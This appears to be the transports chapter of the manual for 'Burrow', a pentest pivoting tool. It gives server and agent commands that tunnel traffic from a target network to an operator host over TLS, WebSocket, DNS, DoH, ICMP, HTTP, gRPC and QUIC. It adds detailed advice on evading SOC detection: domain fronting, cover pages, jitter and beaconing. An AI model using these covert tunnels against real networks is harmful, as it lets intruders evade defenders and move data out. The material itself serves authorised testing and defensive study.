# Transports

Transports are the delivery mechanism — how the agent's traffic gets out of the target network and reaches your server. Every pivoting method (SOCKS5, TUN, TAP, port forwards) rides on top of whatever transport is active.

Think of it this way: the transport is the road, the pivoting method is the vehicle.

## Quick Reference: Server + Agent Command Pairs

| Transport | Server Command | Agent Command |
|-----------|---------------|---------------|
| **Raw TLS** | `burrow server --listen 0.0.0.0:11601` | `burrow agent -c IP:11601 --fp FP` |
| **WebSocket** | `burrow server --listen 0.0.0.0:443 --transport ws` | `burrow agent -c IP:443 --transport ws --fp FP` |
| **DNS** | `burrow server --listen 0.0.0.0:53 --transport dns` | `burrow agent -c tunnel.domain.com:53 --transport dns` |
| **DoH** | *(uses DNS server — no DoH server mode)* | `burrow agent -c tunnel.domain.com:53 --transport doh` |
| **ICMP** | `sudo burrow server --listen 0.0.0.0 --transport icmp` | `sudo burrow agent -c IP --transport icmp` |
| **HTTP** | `burrow server --listen 0.0.0.0:443 --transport http` | `burrow agent -c IP:443 --transport http --fp FP` |
| **gRPC** | `burrow server --listen 0.0.0.0:443 --transport grpc` | `burrow agent -c IP:443 --transport grpc --fp FP` |
| **QUIC** | `burrow server --listen 0.0.0.0:4433 --transport quic` | `burrow agent -c IP:4433 --transport quic --fp FP` |

> **Key rules:** (1) Both sides must use a compatible transport — the server side must be `dns` when the agent uses `doh`. (2) DNS, DoH, and ICMP automatically negotiate end-to-end X25519 + ChaCha20-Poly1305 encryption (`BC01`) over sliding-window ARQ (no `--no-tls` needed; pass `--no-tls` only to disable E2E encryption for debugging). (3) Raw TCP, WebSocket, HTTP, gRPC, and QUIC support TLS and SHA256 fingerprint verification (`--fp`). (4) ICMP requires root/admin privileges on both sides. (5) DoH is agent-side only — the server uses `--transport dns`.

---

## Transport Comparison

```
                    THROUGHPUT vs. STEALTH

  High ┤
       │   ● Raw TCP/TLS
  T    │        Best throughput, standard TLS traffic
  h    │
  r    │          ● WebSocket
  o    │              HTTPS-like, passes most proxies
  u    │
  g    │
  h    │                    ● HTTP
  p    │                        Higher overhead, but blends with web traffic
  u    │
  t    │
       │                              ● DNS
       │                                  Very slow, but almost never blocked
       │
       │                                        ● ICMP
  Low  ┤                                            Slowest, last resort
       └──────────────────────────────────────────────────────────►
                              STEALTH / EVASION
```

---

## Raw TCP/TLS (default)

**Protocol:** Direct TCP connection, wrapped in TLS  
**Port:** Any (default 11601)  
**Root required:** No (unless port < 1024)  
**Throughput:** Full line speed  
**TLS:** Yes — auto-generated Ed25519 self-signed certificate  
**Fingerprint verification:** Supported and recommended

### When to use

Always try this first. It's the fastest, most reliable transport.

### How it works

The agent opens a TCP connection to your server. TLS encrypts everything. From a network perspective, it looks like any other TLS connection to an unknown service. The server auto-generates a self-signed Ed25519 certificate on first run and prints its SHA256 fingerprint. You pass this fingerprint to the agent with `--fp` so it can verify the server's identity without a CA chain.

### Full setup

```bash
# 1. Start server (as root if you want TUN/TAP later)
sudo burrow server --listen 0.0.0.0:11601

# Server prints:
#   [*] Fingerprint: AB:CD:EF:01
#   [*] Burrow server listening on 0.0.0.0:11601 (transport: raw)

# 2. Copy the fingerprint (4-byte hex prefix)

# 3. Deploy agent on target
./burrow agent --connect YOUR_IP:11601 --fp AB:CD:EF:01
```

**Common variations:**

```bash
# Run on port 443 (looks like HTTPS traffic)
sudo burrow server --listen 0.0.0.0:443

# Skip TLS (plaintext — only for testing or trusted networks)
burrow server --listen 0.0.0.0:11601 --no-tls
burrow agent --connect YOUR_IP:11601 --no-tls

# Use custom TLS certificate (instead of auto-generated)
burrow server --listen 0.0.0.0:443 --cert /path/to/cert.pem --key /path/to/key.pem
```

### Detection profile

A persistent TLS connection to an unusual port. SOC teams monitoring for beaconing or unknown destinations may flag this. If you're worried about detection, use port 443 and consider WebSocket instead.

### When it won't work

- Outbound TCP is blocked by firewall
- Egress filtered to only allow HTTP/HTTPS
- Deep packet inspection blocks non-HTTP TLS on port 443

---

## WebSocket

**Protocol:** HTTP/S upgrade to WebSocket (RFC 6455)  
**Port:** 80 (ws) or 443 (wss)  
**Root required:** No  
**Throughput:** Near line speed (minimal HTTP framing overhead)  
**TLS:** Yes — wraps WebSocket in TLS (wss://)  
**Fingerprint verification:** Supported and recommended

### When to use

When raw TCP is blocked but HTTP/HTTPS is allowed. WebSocket starts as an HTTP request, then upgrades to a persistent bidirectional connection. Most firewalls and proxies pass it through without issue.

### How it works

```
Agent → HTTP GET / (Upgrade: websocket) → Server   (customizable via --http-path)
        ↓
      101 Switching Protocols
        ↓
      Bidirectional binary stream (just like raw TCP)
```

The `--transport ws` flag automatically prefixes the address with `ws://` or `wss://` depending on your TLS setting — you don't need to add the scheme yourself. You can customize the upgrade endpoint path on both sides with `--http-path` (e.g., `--http-path /ws/v1`).

### Full setup

```bash
# 1. Start server on port 443 with WebSocket transport
sudo burrow server --listen 0.0.0.0:443 --transport ws

# Server prints:
#   [*] Fingerprint: AB:CD:EF:01
#   [*] Burrow server listening on 0.0.0.0:443 (transport: ws)

# 2. Deploy agent — address can be plain host:port, wss:// is auto-prefixed
./burrow agent --connect YOUR_IP:443 --transport ws --fp AB:CD:EF:01

# You can also specify the full URL explicitly:
./burrow agent --connect wss://YOUR_IP:443 --transport ws --fp AB:CD:EF:01

# Without TLS (testing only):
burrow server --listen 0.0.0.0:8080 --transport ws --no-tls
burrow agent --connect YOUR_IP:8080 --transport ws --no-tls
```

**Tip:** Running WebSocket on port 443 makes the initial connection look like a standard HTTPS request. This is the most stealthy transport option.

### Detection profile

Initial HTTP upgrade request, then persistent WebSocket connection. Looks like a web application using WebSocket (common for real-time apps, chat, dashboards). Blends better than raw TCP on port 443.

### When it won't work

- Proxy strips WebSocket upgrades
- Only HTTP POST/GET allowed (no persistent connections)
- SSL inspection replaces certificates (fingerprint mismatch)

---

## DNS Tunnel

**Protocol:** DNS queries (TXT records over UDP 53) with sliding-window ARQ  
**Root required:** No (unless binding to privileged port 53)  
**Inspired by:** [dnscat2](https://github.com/iagox86/dnscat2) — DNS tunneling concept and protocol design  
**Throughput:** Very low (~110 bytes upstream per query, ~400 bytes downstream per TXT response)  
**Encryption:** Automatic end-to-end X25519 + ChaCha20-Poly1305 (`BC01`) unless `--no-tls` is passed  
**Fingerprint verification:** Not applicable (no TLS handshake; use `--token` / HMAC challenge-response when mTLS/auth is active)

### When to use

When the target network is extremely locked down and only DNS resolution is allowed outbound. DNS is almost never fully blocked because machines need it to function. This is your "it gets through anything" transport.

### How it works

```
Upstream (agent → server):
  Agent encodes reliable ARQ frames as Base32 subdomain labels
  <base32-labels>.<seq>.<sid>.t.tun.yourdomain.com → DNS TXT query → Your DNS server → Decode

Downstream (server → agent):
  Server encodes reliable ARQ response frames as Base64 TXT records
  Agent polls for new data with automatic retransmission on packet loss
```

The agent sends data as Base32 subdomain labels in DNS TXT queries (`<base32-labels>.<seq>.<sid>.t.tun.yourdomain.com`, or `p.<seq>.<sid>.t.tun.yourdomain.com` for polls). The server responds with TXT records containing Base64-encoded payload data, framed with Burrow's shared sliding-window ARQ (`internal/transport/reliable`) and encrypted end-to-end with ephemeral X25519 + ChaCha20-Poly1305 (`BC01`). The `t.tun` zone is hardcoded in Burrow — your NS records must point to the server for this zone to work.

### Full setup

This is the most complex transport to set up because you need a domain with NS records pointing to your server.

```bash
# ─── Step 1: Configure DNS ───────────────────────────────────────
# 
# You need a domain you control (e.g., yourdomain.com).
# Add these DNS records:
#
#   Type   Name                    Value
#   ─────────────────────────────────────────────────────
#   A      tunnel.yourdomain.com   YOUR_SERVER_IP
#   NS     t.tun.yourdomain.com    tunnel.yourdomain.com
#
# This tells resolvers: "queries for *.t.tun.yourdomain.com 
# should be directed to YOUR_SERVER_IP on UDP port 53"

# ─── Step 2: Start server on UDP 53 ─────────────────────────────
sudo burrow server --listen 0.0.0.0:53 --transport dns

# Server prints:
#   [*] Burrow server listening on 0.0.0.0:53 (transport: dns)

# ─── Step 3: Deploy agent ─────────────────────────────────────────
# Connect using the domain name (NOT the IP address).
# End-to-end X25519 + ChaCha20-Poly1305 encryption is negotiated automatically.
./burrow agent --connect tunnel.yourdomain.com:53 --transport dns

# ─── Step 4: Verify ───────────────────────────────────────────────
# From any machine, test that DNS resolves through your tunnel:
dig @tunnel.yourdomain.com test.t.tun.yourdomain.com TXT
# Should return a TXT record (Base64 data or NXDOMAIN for unknown queries)
```

**Important:** You do **not** need `--no-tls` for DNS. By default, Burrow wraps the DNS stream in automatic end-to-end X25519 + ChaCha20-Poly1305 encryption (`BC01`). Only pass `--no-tls` on both sides if you explicitly want to disable E2E encryption for debugging.

### Performance reality

- Expect 1-5 KB/s effective throughput
- SOCKS5 browsing is usable but slow
- TUN mode over DNS works but is painful for anything beyond light recon
- nmap scans will take much longer — use `-sT -Pn --max-retries 1`
- File transfers are possible but slow

### Detection profile

High volume of DNS queries to a single domain with long, random-looking subdomain labels. DNS tunnel detection is well-understood by SOC teams — tools like Zeek, Suricata, and passive DNS monitoring will flag this. However, many organizations don't actively monitor DNS query content.

### When it won't work

- Organization uses a DNS proxy that only resolves known domains
- DNS queries are intercepted and re-resolved (your domain returns different results)
- UDP 53 outbound is blocked (rare, but some high-security environments do this)

---

## DNS-over-HTTPS (DoH)

**Protocol:** DNS queries wrapped in HTTPS requests to public DoH resolvers (Cloudflare, Google) with sliding-window ARQ  
**Root required:** No (agent-side only — no server component)  
**Throughput:** Very low (same encoding overhead as DNS, plus HTTPS framing)  
**Encryption:** Resolver HTTPS + automatic end-to-end X25519 + ChaCha20-Poly1305 (`BC01`) between agent and server unless `--no-tls` is passed  
**Fingerprint verification:** Not applicable (traffic goes to public resolvers; use `--token` when mTLS/auth is active)

### When to use

When DNS tunnel works but you need the traffic to look like normal HTTPS browsing instead of direct DNS queries. DoH wraps the same DNS encoding inside HTTPS requests to Cloudflare (`cloudflare-dns.com`) or Google (`dns.google`), making the traffic indistinguishable from regular web browsing.

This is an **agent-side transport only** — the agent sends data as DNS queries through public DoH resolvers, which forward to your authoritative DNS server. The server side uses `--transport dns` as normal. There is no `burrow server --transport doh`.

**Why no server side?** DoH doesn't work like other transports where both sides speak the same protocol. The agent's traffic goes to Cloudflare or Google's public DoH resolvers over HTTPS — these resolvers then forward the DNS query to your authoritative DNS server via normal DNS. Your server receives it as regular DNS traffic. The DoH layer only exists on the agent side; the server just sees DNS queries arriving at port 53. This is intentional — it's how DoH tunneling works architecturally.

### How it works

```
Agent → HTTPS GET cloudflare-dns.com/dns-query?name=<base32>.<seq>.<sid>.t.tun.yourdomain.com
      → Cloudflare resolves → Your DNS server → Decodes data
      → HTTPS response with TXT record → Agent decodes response
```

The encoding and sliding-window ARQ are identical to the DNS transport (Base32 upstream, Base64 downstream, plus automatic E2E X25519 + ChaCha20-Poly1305 encryption), carried over HTTPS to a public DoH resolver instead of direct UDP.

### Full setup

```bash
# Server side — same as DNS tunnel
sudo burrow server --listen 0.0.0.0:53 --transport dns

# Agent side — use DoH instead of direct DNS (E2E encryption is automatic)
./burrow agent --connect tunnel.yourdomain.com:53 --transport doh

# The agent will tunnel data through Cloudflare/Google DoH resolvers
# to reach your DNS server. No direct DNS traffic leaves the target.
```

**Important:** `--transport doh` is agent-only. The server always uses `--transport dns` to listen for queries. The DoH transport is a client-side evasion technique — the traffic pattern looks like normal HTTPS browsing rather than suspicious DNS queries.

### Detection profile

HTTPS traffic to well-known DoH providers. Very difficult to distinguish from legitimate web browsing. The DNS labels are large and random-looking, which sophisticated DNS monitoring could flag if they examine the actual query content through the DoH resolver.

### When it won't work

- DoH providers are blocked at the network level (rare in most environments)
- The target network blocks all outbound HTTPS (extremely restrictive)
- Direct DNS tunnel works fine and you don't need the HTTPS evasion benefit

> **Note:** DoH has higher latency than direct DNS tunnel because each query goes through an HTTPS round-trip to a public resolver. Use direct DNS tunnel (`--transport dns`) when possible, and DoH only when DNS traffic is being monitored.

---

## ICMP Tunnel

**Protocol:** ICMP Echo Request (Type 8) / Echo Reply (Type 0) with sliding-window ARQ  
**Root required:** Yes — both server and agent need root/admin privileges for raw ICMP sockets  
**Throughput:** Very low (~1400 bytes per packet)  
**Encryption:** Automatic end-to-end X25519 + ChaCha20-Poly1305 (`BC01`) unless `--no-tls` is passed  
**Fingerprint verification:** Not applicable (no TLS handshake; use `--token` / HMAC challenge-response when mTLS/auth is active)  
**Inspired by:** [ptunnel-ng](https://github.com/aintel/ptunnel-ng) — ICMP echo tunneling concept

### When to use

Absolute last resort. When even DNS is monitored or blocked, but ping is allowed. Some networks allow ICMP for diagnostic purposes while blocking everything else.

### How it works

```
Agent  → ICMP Echo Request (Type 8, "BR" prefix + ARQ frame) → Server
Server → ICMP Echo Reply   (Type 0, "BR" prefix + ARQ frame) → Agent
```

Data is embedded in the ICMP payload field with a 2-byte `BR` magic prefix, framed with Burrow's shared sliding-window ARQ (`internal/transport/reliable`), and encrypted end-to-end with ephemeral X25519 + ChaCha20-Poly1305 (`BC01`). The server replies with ICMP Type 0 Echo Replies matching the agent's Echo ID and demultiplexes sessions by `(remoteAddr, echo.ID)`, so NAT/firewalls accept replies and multiple concurrent agents can connect simultaneously (even from behind the same NAT). Both sides need root/admin access because ICMP requires raw sockets.

### Full setup

```bash
# 1. Start server (requires root)
sudo burrow server --listen 0.0.0.0 --transport icmp

# Server prints:
#   [*] Burrow server listening on 0.0.0.0 (transport: icmp)

# 2. Deploy agent (also requires root, no port number needed)
sudo ./burrow agent --connect YOUR_IP --transport icmp

# Note: the --listen address for ICMP uses 0.0.0.0 (no port).
# The agent --connect uses just the IP address, no port.
```

**Important:** ICMP doesn't use ports — the `--listen` and `--connect` addresses are just IP addresses. You do **not** need `--no-tls`; end-to-end X25519 + ChaCha20-Poly1305 encryption is enabled by default (pass `--no-tls` on both sides only to disable E2E encryption for debugging). Root/admin is mandatory on both sides because ICMP requires raw socket access.

### Detection profile

Persistent ICMP traffic with large payloads. Normal ping packets are 64 bytes; ICMP tunnel packets are much larger and continuous. Any decent IDS will flag this. Use only when all other transports fail.

### When it won't work

- ICMP is blocked outbound (many corporate firewalls drop it)
- ICMP payload inspection strips non-standard payloads
- You don't have root on the agent

---

## HTTP Transport

**Protocol:** HTTP POST/GET requests  
**Port:** 80 (http) or 443 (https)  
**Root required:** No  
**Throughput:** Moderate (HTTP framing overhead + polling for downstream data)  
**TLS:** Supported — runs over HTTPS when TLS is enabled  
**Fingerprint verification:** Supported when using TLS

### When to use

When WebSocket upgrades are blocked but raw HTTPS is allowed. The HTTP transport uses standard HTTP POST and GET requests — no WebSocket upgrade, no persistent connections — so it works through even the most restrictive web proxies and WAFs.

The server serves a fake HTML page on `GET /` that returns `<h1>It works!</h1>` — this provides cover traffic that makes the server look like a normal web server to anyone browsing to it.

### How it works

```
Agent → POST /t/connect  → Server (creates stream, returns ID)
Agent → POST /t/data?s=ID → Server (sends upstream data)
Agent → GET  /t/data?s=ID → Server (polls for downstream data, 204 if empty)
Agent → POST /t/close?s=ID → Server (closes stream)
```

The agent polls for downstream data. When the server has data to send, it returns it in the response body (200 OK with payload). When there's nothing to send, it returns 204 No Content. This eliminates the need for persistent connections while maintaining bidirectional data flow.

### Full setup

```bash
# With TLS (recommended — looks like HTTPS traffic)
sudo burrow server --listen 0.0.0.0:443 --transport http

# Server prints:
#   [*] Fingerprint: AB:CD:EF:01
#   [*] Burrow server listening on 0.0.0.0:443 (transport: http)

# Agent — address can be plain host:port, https:// is auto-prefixed
./burrow agent --connect YOUR_IP:443 --transport http --fp AB:CD:EF:01

# Custom path prefix (both sides) + agent-side evasion headers/jitter:
sudo burrow server --listen 0.0.0.0:443 --transport http --http-path /api/v2
./burrow agent --connect YOUR_IP:443 --transport http --fp AB:CD:EF:01 \
  --http-path /api/v2 --host-header cdn.example.com --poll-jitter 30

# Without TLS (testing only):
burrow server --listen 0.0.0.0:8080 --transport http --no-tls
burrow agent --connect YOUR_IP:8080 --transport http --no-tls

# You can also specify the full URL:
./burrow agent --connect https://YOUR_IP:443 --transport http --fp AB:CD:EF:01
```

**Tip:** Port 443 with TLS makes this look like HTTPS traffic. The cover page on `GET /` makes the server blend in as a generic web server.

### Session timeout and long-polling

HTTP transport sessions use **30-second server-side long-polling** for downstream reads and are reclaimed after **24 hours of inactivity**. If a network interruption drops the session, the agent auto-reconnects with exponential backoff.

### Detection profile

Repeated POST/GET requests to `/t/data` and `/t/connect` paths (customizable with `--http-path`, plus optional `--host-header`, `--sni`, `--header`, and `--poll-jitter` on the agent). The cover page on `GET /` provides plausible deniability. WAFs that block WebSocket may still allow this since it uses standard HTTP methods.

### When it won't work

- Deep packet inspection that analyzes HTTP timing patterns
- Egress proxies that require Kerberos-only authentication (NTLM proxies are supported via `--proxy-ntlm`)
- Very strict content filtering that blocks POST to unknown paths

> **Note:** The HTTP transport (`burrow server --transport http`) is different from the HTTP tunnel (`burrow tunnel server` / `burrow tunnel client`). The transport is the agent-to-server carrier. The tunnel is a standalone HTTP-level relay for when you can't deploy a Burrow binary on the target. See [Pivoting Methods](Pivoting-Methods.md) for the tunnel.

---

## gRPC Transport

**Protocol:** gRPC streaming over HTTP/2  
**Port:** Any (443 recommended for firewall evasion)  
**Root required:** No  
**Throughput:** High (HTTP/2 multiplexing)  
**TLS:** Yes — enabled by default with auto-generated Ed25519 cert (`--no-tls` supported for plaintext h2c testing)  
**Fingerprint verification:** Supported and recommended

### When to use

When you need to blend in with corporate environments that allow gRPC/HTTP/2 traffic, or when you're traversing HTTP/2-aware proxies that would otherwise interfere with raw TCP. gRPC uses standard HTTP/2 framing, which passes through most enterprise proxies and load balancers.

### Full setup

```bash
# 1. Start server with gRPC transport
sudo burrow server --listen 0.0.0.0:443 --transport grpc

# Server prints:
#   [*] Fingerprint: AB:CD:EF:01
#   [*] Burrow server listening on 0.0.0.0:443 (transport: grpc)

# 2. Deploy agent
./burrow agent --connect YOUR_IP:443 --transport grpc --fp AB:CD:EF:01
```

### Detection profile

gRPC over TLS on port 443 looks like microservice-to-microservice communication. Extremely common in cloud-native environments. Low detection risk in most corporate networks.

### When it won't work

- Proxies that only allow HTTP/1.1 (no HTTP/2 support)
- Deep packet inspection that blocks unknown gRPC service names

---

## QUIC Transport

**Protocol:** QUIC (UDP-based, multiplexed, encrypted)  
**Port:** Any UDP port (4433 common for QUIC)  
**Root required:** No  
**Throughput:** High — comparable to raw TCP, with lower latency on lossy links  
**TLS:** Yes — always required by QUIC (auto-generated Ed25519 cert if not provided)  
**Fingerprint verification:** Supported and recommended

### When to use

When you need low-latency transport that survives connection resets and network changes. QUIC is UDP-based and handles packet loss natively, making it well-suited for unstable connections. If the target environment allows outbound UDP, QUIC can offer better performance than TCP-based transports under adverse network conditions.

### Full setup

```bash
# 1. Start server with QUIC transport
sudo burrow server --listen 0.0.0.0:4433 --transport quic

# Server prints:
#   [*] Fingerprint: AB:CD:EF:01
#   [*] Burrow server listening on 0.0.0.0:4433 (transport: quic)

# 2. Deploy agent
./burrow agent --connect YOUR_IP:4433 --transport quic --fp AB:CD:EF:01
```

### Detection profile

QUIC on UDP 4433 is unusual. QUIC on UDP 443 (used by HTTP/3) is increasingly common but requires specific server configuration. QUIC generates persistent UDP flows with large payloads, which network monitoring can flag.

### When it won't work

- UDP is blocked outbound (common in restrictive networks)
- QUIC packets are identified and filtered by DPI
- The target can only reach TCP ports

---

## Transport Selection Flowchart

```
Can the agent reach your server on a TCP port?
├── YES ─── Is the port filtered to HTTP/S only?
│           ├── YES → WebSocket (ws/wss) or HTTP transport
│           └── NO  → Raw TCP/TLS (fastest, simplest)
│
└── NO ──── Can the agent resolve DNS names?
            ├── YES → Is DNS traffic monitored?
            │         ├── YES → DoH (traffic looks like HTTPS browsing)
            │         └── NO  → DNS tunnel (slow but reliable)
            └── NO  ─── Can the agent send ICMP (ping)?
                        ├── YES → ICMP tunnel (last resort, needs root)
                        └── NO  → HTTP tunnel (deploy via webshell
                                  if you can reach an HTTP port)
```

## Transport Comparison Table

| | Raw TLS | WebSocket | DNS | DoH | ICMP | HTTP | gRPC | QUIC |
|---|---|---|---|---|---|---|---|---|
| **Setup complexity** | Simple | Simple | Domain + NS records | Domain + NS records | Simple (root needed) | Simple | Simple | Simple |
| **Root on agent** | No | No | No | No | Yes | No | No | No |
| **Typical throughput** | 10+ MB/s | 10+ MB/s | 1-5 KB/s | 1-5 KB/s | 1-5 KB/s | 5-10 MB/s | 10+ MB/s | 10+ MB/s |
| **Latency** | Low (ms) | Low (ms) | Medium (50ms polls) | High (HTTPS overhead) | Medium | Medium (polling) | Low (ms) | Low (ms) |
| **Survives proxy** | Maybe | Usually | Yes | Yes | N/A | Yes | Usually (HTTP/2) | No (UDP only) |
| **TLS / E2E crypto** | TLS | TLS | E2E ChaCha20-Poly1305 | Resolver HTTPS + E2E ChaCha20 | E2E ChaCha20-Poly1305 | TLS | TLS (`--no-tls` ok) | TLS (required) |
| **mTLS / Auth** | TLS client cert | TLS client cert | HMAC challenge-response | HMAC challenge-response | HMAC challenge-response | TLS client cert | TLS client cert | TLS client cert |
| **Fingerprint verify** | Yes | Yes | No | No | No | Yes | Yes | Yes |
| **Detection risk** | Medium | Low | Medium-High | Low | High | Low | Low | Medium |
| **Works through NAT** | Yes | Yes | Yes | Yes | Yes (Type 0 reply) | Yes | Yes | Yes |
| **Best for** | Default | Firewall bypass | Locked networks | DNS-monitored networks | Nothing else works | Restrictive proxies | HTTP/2-aware proxies | Low-latency, lossy links |
| **Server support** | ✓ | ✓ | ✓ | ✗ (agent only) | ✓ | ✓ | ✓ | ✓ |

## TLS, mTLS, and Fingerprint Verification

Five transports support TLS: raw, WebSocket, HTTP, gRPC, and QUIC. DNS, DoH, and ICMP transports do not use TLS — instead they automatically negotiate end-to-end encryption at the application layer (ephemeral X25519 + ChaCha20-Poly1305, `BC01` wire format) unless `--no-tls` is explicitly passed.

### Three security modes

| Mode | How it's activated | What it means |
|------|------|----------------|
| **mTLS** | `burrow server --mtls`, or WebUI `POST /api/payload/gen`, or restarting `burrow server` after offline `burrow payload gen` creates `~/.burrow/` CA | Server requires a CA-signed client cert on TLS transports (or HMAC challenge-response on DNS/ICMP). Generated payloads (`raw`/`ws`) embed credentials; standalone `burrow agent` can pass `--client-cert`/`--client-key`/`--ca` or `--token`. |
| **TLS only** | Default (no `~/.burrow/` CA and no `--mtls`) | Server presents a self-signed Ed25519 cert; agent pins by `--fp` SHA256 prefix. |
| **Plaintext** | `--no-tls` | Disables TLS (on raw/ws/http/grpc) or E2E ChaCha20-Poly1305 (on dns/doh/icmp). Only for testing or already-encrypted channels. |

### Server fingerprint

On startup, the server prints its TLS cert fingerprint:

```
[*] Fingerprint: AB:CD:EF:01
[*] Burrow server listening on 0.0.0.0:11601 (transport: raw)
```

When using a generated payload, the fingerprint is embedded automatically. When connecting with the full `burrow agent` binary, pass it manually:

```bash
# 4-byte hex prefix — prefix match against the SHA256 fingerprint
./burrow agent --connect IP:11601 --fp AB:CD:EF:01
```

The agent performs a SHA256 fingerprint prefix-match before sending any data. This prevents MITM attacks without needing a CA chain.

### DNS, DoH, and ICMP — HMAC-SHA256 challenge-response authentication

DNS, DoH, and ICMP have no TLS layer. When mTLS/auth is active on the server (`--mtls` or `~/.burrow/auth.token` present), these transports authenticate using an **HMAC-SHA256 challenge-response** (the server sends a random nonce; the agent replies with `HMAC-SHA256(token, nonce)` verified in constant time — the raw secret is never transmitted on the wire):

```bash
# Server — requires HMAC challenge-response using ~/.burrow/auth.token
sudo burrow server --listen 0.0.0.0:53 --transport dns --mtls

# Agent — pass the hex token from ~/.burrow/auth.token (burrow payload gen supports raw/ws only)
./burrow agent --connect tunnel.yourdomain.com:53 --transport dns --token <HEX_TOKEN>
```

See [mTLS](mTLS.md) for the full CA, certificate, and HMAC token lifecycle.

## Mixing Transports and Pivot Methods

The transport and pivot method are independent choices. Any combination works:

```
Transport: DNS   + Pivot: TUN    = Full IP access over DNS (slow but works)
Transport: Raw   + Pivot: SOCKS5 = Fast proxy access (most common)
Transport: WS    + Pivot: TAP   = L2 bridge over WebSocket (Responder through HTTPS)
Transport: HTTP  + Pivot: SOCKS5 = Proxy access through restrictive proxy
Transport: ICMP  + Pivot: SOCKS5 = TCP proxy over ping (last resort)
Transport: DoH   + Pivot: SOCKS5 = Proxy over HTTPS to DoH resolver (evades DNS monitoring)
```

Choose the transport based on what egress is available. Choose the pivot method based on what traffic you need to send. They're separate decisions.

## Transport × Method Compatibility

Not all pivoting methods work well over all transports. Low-bandwidth transports (DNS, DoH, ICMP) can technically carry any protocol, but latency and throughput make some methods impractical.

| Method | Raw TLS | WebSocket | DNS | DoH | ICMP | HTTP | Notes |
|--------|---------|-----------|-----|-----|------|------|-------|
| **SOCKS5** | ✓ Fast | ✓ Fast | ⚠ Painful | ⚠ Painful | ⚠ Last resort | ✓ Good | TCP over low-BW transports works but is slow |
| **Port Forward** | ✓ Fast | ✓ Fast | ⚠ Usable | ⚠ Usable | ⚠ Last resort | ✓ Good | Single TCP stream over DNS/ICMP is tolerable |
| **Reverse Forward** | ✓ Fast | ✓ Fast | ⚠ Usable | ⚠ Usable | ⚠ Last resort | ✓ Good | Agent→server connection works over any transport |
| **TUN** | ✓ Fast | ✓ Fast | ✗ Unusable | ✗ Unusable | ✗ Unusable | ⚠ Slow | Raw IP packets need bandwidth; DNS/ICMP far too slow |
| **TAP** | ✓ Fast | ✓ Fast | ✗ Unusable | ✗ Unusable | ✗ Unusable | ⚠ Slow | Ethernet frames need bandwidth + broadcast |
| **HTTP Tunnel** | ✓ Fast | ✓ Fast | ✓ Works | ✓ Works | ⚠ Works | N/A | HTTP tunnel is standalone; transport is the carrier |
| **HTTP Proxy** | ✓ Fast | ✓ Fast | ✗ Unusable | ✗ Unusable | ✗ Unusable | ✓ Good | HTTP proxy needs bandwidth for large responses |
| **Pivot Chain** | ✓ Fast | ✓ Good | ⚠ Very slow | ⚠ Very slow | ✗ Unusable | ⚠ Slow | Each hop adds latency; low-BW × multi-hop = unusable |
| **Relay** | ✓ Fast | ✓ Fast | ⚠ Usable | ⚠ Usable | ⚠ Last resort | ✓ Good | Relay is standalone; works over any bidirectional channel |

**Key insights:**
- **TUN and TAP over DNS/DoH/ICMP are effectively unusable** — these methods require sending many small IP packets rapidly, which low-bandwidth transports can't handle
- **SOCKS5 and port forwards work over any transport** — they're just TCP streams, but expect 1-5 KB/s over DNS/DoH/ICMP
- **Pivot chains over DNS are technically possible but impractical** — each hop adds latency on top of already slow transport
- **HTTP tunnel is special** — it's a standalone method, not an agent-server transport. The "transport" column represents how you'd carry the tunnel client connection to the target

## Multi-Transport Fallback

The agent supports comma-separated transports for automatic fallback on reconnect. If the first transport fails, the agent cycles to the next:

```bash
# Try WebSocket first, fall back to DNS if blocked
# TLS + --fp apply to ws; DNS automatically negotiates E2E X25519 + ChaCha20-Poly1305
./burrow agent -c 10.0.0.1:443 --transport "ws,dns" --fp AB:CD:EF:01

# Try raw TCP, then WebSocket — both support TLS, so --fp applies to both
./burrow agent -c 10.0.0.1:11601 --transport "raw,ws" --fp AB:CD:EF:01

# Try raw TCP, then WebSocket, then DNS
./burrow agent -c 10.0.0.1:11601 --transport "raw,ws,dns" --fp AB:CD:EF:01
```

On each reconnection attempt, the agent advances to the next transport in the list. TLS transports (`raw`, `ws`, `http`, `grpc`, `quic`) use TLS + `--fp`, while `dns`, `doh`, and `icmp` automatically use E2E ChaCha20-Poly1305 without requiring `--no-tls`.

**Important:** DoH can be included in the fallback list since it's a client-side transport. The server must use `--transport dns` to receive the traffic regardless of whether the agent uses DNS or DoH.

## Common Flags Reference

| Flag | Server | Agent | Applies To |
|------|--------|-------|-----------|
| `--transport, -t` | ✓ | ✓ | All transports — server and agent must be compatible (single transport or agent fallback list) |
| `--listen, -l` | ✓ | — | Server listen address (e.g., `0.0.0.0:53` for DNS) |
| `--connect, -c` | — | ✓ | Agent target address |
| `--no-tls` | ✓ | ✓ | Disables TLS (raw/ws/http/grpc) or E2E ChaCha20-Poly1305 (dns/doh/icmp). Not supported on QUIC. |
| `--fp, -f` | — | ✓ | Verify server SHA256 fingerprint prefix (raw/ws/http/grpc/quic, recommended). Auto-embedded in generated payloads. |
| `--cert` / `--key` | ✓ | — | Custom server TLS cert/key (overrides auto-generated Ed25519 cert) |
| `--mtls` | ✓ | — | Enforce mutual TLS (client cert on TLS transports; HMAC challenge-response on DNS/ICMP) |
| `--client-cert` / `--client-key` / `--ca` | — | ✓ | Client certificate, private key, and CA cert for standalone mTLS connections |
| `--token` | — | ✓ | Hex auth token (from `~/.burrow/auth.token`) for HMAC challenge-response on DNS/DoH/ICMP |
| `--http-path` | ✓ | ✓ | Custom HTTP/WebSocket path prefix (default `/` for WS, `/t` for HTTP) |
| `--host-header` | — | ✓ | Override HTTP `Host` header (HTTP/WebSocket domain fronting) |
| `--sni` | — | ✓ | Override TLS SNI server name |
| `--header` | — | ✓ | Custom HTTP header `Key: Value` (repeatable, HTTP/WebSocket) |
| `--poll-jitter` | — | ✓ | HTTP polling jitter percentage (`0`–`100`) |
| `--max-retries` | — | ✓ | Max agent reconnection attempts (`0` = infinite) |
| `--beacon` | — | ✓ | Beacon interval (e.g., `30s`, `2m`) — agent disconnects between polls |
| `--kill-date` | — | ✓ | Self-destruct after RFC3339 timestamp |
| `--schedule` | — | ✓ | Only connect during hours (e.g., `08:00-18:00`, overnight ranges supported) |